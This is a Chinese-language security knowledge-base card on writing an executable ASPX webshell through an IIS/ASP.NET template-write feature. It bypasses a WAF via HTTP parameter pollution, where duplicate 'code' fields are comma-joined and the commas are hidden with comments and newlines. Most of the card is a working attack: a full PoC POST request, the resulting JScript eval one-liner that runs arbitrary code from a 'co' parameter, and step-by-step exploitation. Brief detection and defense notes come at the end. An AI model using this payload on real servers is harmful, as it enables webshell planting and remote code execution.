---
id: web-dotnet-iis-aspx-hpp-comma-join-waf-bypass
title: IIS+ASP.NET 模板写入点 HPP 绕 WAF：重复 code 参数被逗号拼接，用 // 与换行吃掉逗号写入可执行 ASPX
type: scenario
domain: web
path: web/dotnet/iis
technique: aspnet-hpp-comma-join-aspx-waf-bypass
tags:
- dotnet
- aspnet
- iis
- hpp
- waf-bypass
- aspx
- webshell
- file-write
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1198
  verified_at: '2026-12-14T00:11:06+08:00'
  notes: 已对照原文全文与全部11张图片核对：重复 code 参数 111&code=222 逗号拼接回显 111,222、code=111//&code=%0a222 生成 111//,换行222、三段 payload 生成 hello,world、JScript eval/*-/*-*/(a/*&code=*/) 一句话及 co=Response.Write(1111) 回显 1111 均与卡一致；菜刀因 WAF 不可用已在卡内注明。未验证点：PoC 未在本机复跑
url: /docs/web/dotnet/iis/web-dotnet-iis-aspx-hpp-comma-join-waf-bypass/
draft: false
kb_aliases:
- HTTP 参数污染绕 WAF
- 重复 code 参数 aspx
- Request.Form 逗号拼接
- aspx // 注释绕 WAF
- eval/*-/*-*/ 拆分
- 模板写入 aspx webshell
---

## 一句话结论

IIS+ASP.NET 站点的模板/内容写入功能会把请求参数直接落成 `.aspx` 文件，WAF 拦截正常的 `<% ... %>` 语句时，可利用 HTTP 参数污染：提交多个同名 `code` 字段，ASP.NET 的 `Request.Form["code"]` 会把它们按逗号拼接成一个值，而 WAF 只逐个检查各字段、每段都不含完整恶意特征；再用 ASPX 支持的 `//` 行注释让第一个逗号落进注释、`%0a` 换行结束注释，用 `/*,*/` 吃掉表达式内的逗号，并把 `<%`/`%>`、`eval(`、`Request` 等关键字拆到不同参数或字符串拼接里，即可写出可执行的 ASPX 一句话木马并执行任意代码。

## 原理

- **写入点**：后台「新建模板」功能把 `code` 参数内容直接写入 `.aspx` 模板文件，文件位于 Web 可访问目录、由 ASP.NET 解析。
- **ASP.NET 的 HPP 行为**：当表单里出现多个同名字段（`code=111&code=222`）时，`Request.Form["code"]` / `Request["code"]` 返回按逗号拼接的字符串 `111,222`（`Request.Form.GetValues` 才返回数组）。后端取单值写入文件，于是文件内容就是各段用逗号连接的结果。
- **WAF 与后端解析差异**：WAF 按字段逐值检查（或只检查第一个值），每个片段单独看都不构成完整规则；真正拼接发生在后端取参之后，WAF 从未检查拼接结果。这是参数污染型 parser differential。
- **逗号中和**：拼接会在片段间插入逗号，直接写入会破坏 ASPX 语法。ASPX 代码块支持 `//` 行注释：把第一段以 `//` 结尾，则后面的 `,` 落进注释；第二段以 `%0a` 开头，换行结束行注释并开始真正的代码。表达式内部的逗号用 `/*,*/` 块注释吃掉（`eval/*-/*-*/(a/*,*/)` 等价于 `eval(a)`）。
- **关键字拆分**：WAF 还拦 `Request`、`eval(xxx)` 等。`eval` 与 `(` 之间插 `/*-/*-*/` 块注释破坏正则；`Request` 写成 `"Req"+"uest"` 字符串拼接，最终由 `eval` 还原执行；`<%`、`%>` 也分别放在不同参数里，单看任一参数都不完整。
- **最终执行**：拼出的文件等价于 `<%@ Page Language=Jscript %><% var a="eval(Request.Item[\"co\"],\"unsafe\");"; eval(a); %>`，访问该 aspx 并传入 `co=Response.Write(1111);` 即执行任意 JScript 代码。
- 危害：从"模板写入功能 + WAF 拦截"升级为 Web 目录写入可执行 ASPX 木马，取得服务器端代码执行。

## 触发条件

- 目标为 IIS 10 + ASP.NET 4.x（原文环境），存在把请求内容直接写入 `.aspx` 文件的功能且文件可 Web 访问。
- WAF 对请求参数逐值/逐字段检查，未按后端语义拼接同名参数后再检测；未额外拦截大量重复参数。
- 后端取参使用 `Request.Form["code"]`/`Request["code"]` 这类返回逗号拼接值的写法（而非 `GetValues()[0]`）。
- 页面语言（JScript/C#）支持 `//` 与 `/* */` 注释，且模板内容不会被服务端转义或二次编码。

## 利用步骤

1. 确认写入功能：提交 `code=<%111%>` 等简单内容，访问生成的 aspx 验证内容落盘并可解析。
2. 确认拦截边界：提交完整 `<%@ Page ... %><% Response.Write("hello,world"); %>` 被 WAF 拦截。
3. 验证 HPP：提交 `code=111&code=222`，访问文件显示 `111,222`，确认 ASP.NET 逗号拼接。
4. 验证逗号中和：提交 `code=111//&code=%0a222`，生成的源码中逗号位于 `//` 之后、换行之前，被注释掉。
5. 拆分语句：第一段放 `<%@ Page Language=Jscript %><% //`，第二段以 `%0a` 开头放代码，第三段补 `%>`；关键字用注释/字符串拼接拆开。
6. 写入一句话：提交最终三段 payload，访问生成的 aspx，传 `co=Response.Write(1111);` 验证执行（原文回显 1111）。
7. 用兼容该参数的客户端（或直接构造请求）以 `co` 参数执行命令；原文菜刀因 WAF 无法直接连接，但 eval 原语已验证可用。

## PoC

```http
POST /Manager/page/<模板接口> HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: ASP.NET_SessionId=<...>

id=2&name=test11&desc=test&code=<%@ Page Language = Jscript %><% //&code=%0avar+a%3d"ev"%2b"al"%2b"(Reque"%2b"st.Item[\"c"%2b"o\"],"%2b"\"uns"%2b"afe\")%3b"%3b eval/*-/*-*/(a/*&code=*/);%>&type=2&path=../<目录>&oldname=<...>
```

生成的文件内容（等价）：

```aspx
<%@ Page Language = Jscript %><%//,
var a="ev"+"al"+"(Reque"+"st.Item[\"c"+"o\"],"+"\"uns"+"afe\");"; eval/*-/*-*/(a/*,*/);%>
```

执行验证：

```http
POST /<生成路径>/xxx.aspx HTTP/1.1
Content-Type: application/x-www-form-urlencoded

co=Response.Write(1111);
```

说明：payload 与截图取自原文实测（HPP 逗号拼接、`//`+换行、`eval/*-/*-*/(a/*,*/)`、`Response.Write(1111)` 回显均与原文一致）；未在本机复跑，仅限授权测试。

## 变体与关联

- 变体：ASPX 代码块语言为 C# 时 `//`、`/* */` 注释同样成立，只需调整一句话的语法；JScript 下 `eval(code, "unsafe")` 允许执行危险语句。
- 变体：除 `code` 外任何被后端单值读取并落盘的参数都可承载；参数顺序与段数可按后端拼接顺序调整，逗号用 `//`、`/* */` 或语言允许的其它注释吞掉。
- 关联：既有 HPP 认证数据不一致卡（同名参数后端取拼接值/取首值差异导致校验绕过）与 SQLi HPP 卡（不同后端取值规则）；ASPX 源码语法混淆卡（D盾查杀层，与本卡的请求层 WAF 绕过互补）；文件上传 WAF 垃圾填充卡（同为内容检测绕过）。
- 边界：后端若用 `GetValues` 只取首值、或把重复参数拒绝，HPP 不成立；WAF 若按后端语义先拼接再检测、或对重复参数告警，本链失效；模板写入目录不解析脚本或内容被转义时无危害。

## 检测与防御

- 检测：同一请求出现多个同名 `code`/内容参数；参数值含 `//`、`%0a`、`/*`、`*/`、`<%@ Page`、`eval`、`Request` 等 ASPX/脚本片段；Web 目录新增 aspx 文件且内容含跨行注释拼接特征。
- 防御：WAF 按后端语义归一化（拼接同名参数）后再检测，并对重复参数直接告警/拒绝；模板内容做服务端白名单与转义，模板文件存 Web 根之外且不可解析执行；写入目录禁止脚本执行；对后台模板功能加二次确认与审计。
